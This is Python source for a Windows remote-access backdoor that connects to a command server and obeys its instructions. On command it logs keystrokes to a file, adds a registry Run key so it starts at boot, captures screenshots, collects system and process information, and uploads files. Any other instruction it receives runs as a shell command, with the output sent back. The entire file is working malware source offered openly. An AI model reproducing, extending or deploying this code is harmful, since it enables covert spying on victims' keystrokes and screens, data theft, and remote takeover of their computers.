import struct
import sys

from pynput import keyboard
import threading
import winreg
import os
import mss
import mss.tools
import subprocess
import socket
import platform
import psutil
import time
import _struct

global s
HOST = '127.0.0.1'  # The server's hostname or IP address
PORT = 30303        # The port used by the server
global conn

def write_to_file(key):
#This function is invoked by listener whenever a key is pressed
# convert the key to string
    keylog=str(key)
    #do some encoding such remove evey ' by null or enter by newline....
    keylog=keylog.replace("'","")
    if keylog=='key.space':
        keylog=" "
    if keylog=='key.enter':
        keylog="\n"

#Append the key to the keylog.txt file
    with open('keylog.txt', 'a') as file:
        file.write(keylog)

def keylog_start():
    #this function is called to start the keylogger
    global Listener
    #create a keyboard listener that listen the the keyboard keypress event. once the key is pressed it
    #call write_to_file function
    with keyboard.Listener(on_press=write_to_file) as Listener:
        #activate the listener
       Listener.join()

def keylog(state):
    if state:
    #create a thread to handle the keylogger
      keylog_thread =threading.Thread(target=keylog_start)
    #start the thread
      keylog_thread.start()
      sendmsg("Key logger started successfully. log will be store in the file 'keylog.txt'")

    else:
        Listener.stop()
        sendmsg("Key logger stoped successfully")


def findpath():
    script_path = os.path.abspath(__file__)
    script_dir = os.path.dirname(script_path)



def persist_malware(state):
    #this function is called to make the backdoor persistant. it will run automatically
    #whenenver the window boot
    # Define the root key and the path for the new subkey
    # HKEY_CURRENT_USER is abbreviated as HKCU
    # we will create ky called mypath on the path given below and assign this key the path
    #of the backdoor file
    hive = winreg.HKEY_CURRENT_USER
    key_path = r"Software\\Microsoft\\Windows\\CurrentVersion\\Run"  # The r prefix handles backslashes correctly
    value_name = "mypath"
    value_data = os.path.abspath(__file__)

    if state:
        try:
            # Create or open the key with the necessary permissions (KEY_WRITE)
            # CreateKeyEx opens the key if it already exists, or creates it if it doesn't.
            key = winreg.CreateKeyEx(hive, key_path, 0, winreg.KEY_WRITE)

            # Set a string value (REG_SZ) inside the key
            winreg.SetValueEx(key, value_name, 0, winreg.REG_SZ, value_data)
            sendmsg("Registry key "+"HKEY_current_user\\"+"\\"+key_path+" set successfully"+'\n'+ " with mypath valuename"+'\n' )
            print(f"Registry key '{key_path}' created and value set successfully.")

        except PermissionError:
            #print( "Permission denied. Try running the script as an administrator, or use HKEY_CURRENT_USER if you are using HKEY_LOCAL_MACHINE.")
            sendmsg("Permission denied. Try running the script as an administrator, or use HKEY_CURRENT_USER if you are using HKEY_LOCAL_MACHINE.")
        except Exception as e:
            #print(f"An error occurred: {e}")
            sendmsg("An error occurred: "+e.__str__())
        finally:
            # Always close the key when you are done to avoid access violations
            if key:
                winreg.CloseKey(key)
                #print("Key closed.")
    if not state:
        try:
           # key_to_delete="mypath"
            # Open the parent key with necessary access rights
            with winreg.OpenKey(hive, key_path, 0, winreg.KEY_ALL_ACCESS) as key:
                winreg.DeleteValue(key, value_name)
                #print(f"Successfully deleted key: {os.path.join(key_path, value_name)}")
                sendmsg("Successfully deleted key: "+"HKEY_current_user\\"+os.path.join(key_path, value_name).__str__())
        except OSError as e:
           # print(f"Error deleting key: {e}")
           #print("Note: The key might not be empty, or you might lack permissions.")
           sendmsg("Error deleting key: "+e.__str__()+'\n'+"Note: The key might not be empty, or you might lack permissions."+'\n')


def capture_screen():
    with mss.mss() as sct:
        # Capture the entire screen
        screenshot = sct.grab(sct.monitors[1])  # monitors[0] is all screens, monitors[1] is primary
        # Save to the file
        mss.tools.to_png(screenshot.rgb, screenshot.size, output="screenshot_mss.png")

        sendmsg("Screenshot saved as screenshot_mss.png")

def run(cmd):
    #This function will be called in order to run and CMD command
    #print(cmd)
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    # now we can the output and error.

    if result.returncode == 0:
       sendmsg(result.stdout.__str__())
    else:
        sendmsg(result.stderr.__str__())

def send_frame(payload):
    # The struct. pack Return a bytes object containing the values
    # v1, v2, … packed according to the format string format
    # the ">" means make the data as per big Indian format
    # (stores the most significant byte (MSB) of multi-byte data
    # at the lowest memory address)
    s.sendall(struct.pack(">I", len(payload)) + payload)


def recv_exact(n):
    #create buffer as array of bytes
    buf = bytearray()
    chunk = s.recv(n)
    if not chunk:
        return None
    buf += chunk
    return bytes(buf)


def recv_frame():
    header = recv_exact(4) #receive exactly 4 bytes
    if header is None:
        return None
    #convert the 4 bytes to integer using big indian format
    #to generate an integer: the length of the file
    (length,) = struct.unpack(">I", header)

    return recv_exact( length)

def sendfile(path):
    with open(path, "rb") as fh:
        block = fh.read()  # read the whole file in one shot
    send_frame(block)
def shell():
    #This function calls the function that will execute the command received
    while True:
 #      action=input("enter action")
       action=s.recv(1024).decode()
       if action.lower()=="keylog_start":
           keylog(True)
       elif action.lower()=="keylog_stop":
           keylog(False)
       elif action.lower()=="persist_start":
           persist_malware(True)
       elif action.lower() == "persist_stop":
           persist_malware(False)
       elif action.lower()=="capture_screen":
           capture_screen()
       elif action.lower()=="getinfo":
           getsysinfo()
       elif action.lower()=="sendfile":
            filename = s.recv(1024).decode()
            if os.path.isfile(filename):
                sendfile(filename)
            else:
                s.send("error file not found")
       elif action.lower()=="exit":
           break
       else:
           #print("run()")
           run(action)

def sendmsg(msg):
     s.send(msg.encode())


def getsysinfo():
    #this function will get information about the system and retrieve the list
    # of running processes
    global hostname
    global sysinfo
    hostname=socket.gethostname()
    ipaddr=socket.gethostbyname(hostname)
    global sysinfo

    sysinfo=""
    sysinfo="Host name: "+ hostname +'\n'+"IP Address: "+ipaddr+'\n'+ "Processor: " +platform.processor()+'\n'+"System: "+platform.system()+"  Version: "+platform.version()+'\n'
    sysinfo=sysinfo+"Pid\t"+"proc name\t"+"Stautus\t"+"CPU%\t"+"memory%\n"
    for proc in psutil.process_iter(['pid', 'name', 'status', 'cpu_percent', 'memory_percent']):
            # Get process info as a dictionary
            process_info = proc.info
            sysinfo=sysinfo+process_info.__str__()+'\n'
    sendmsg(sysinfo)




def main():

     global s
     s= socket.socket(socket.AF_INET, socket.SOCK_STREAM)
     s.connect((HOST, PORT))
     sendmsg("Hello")
     shell()

main()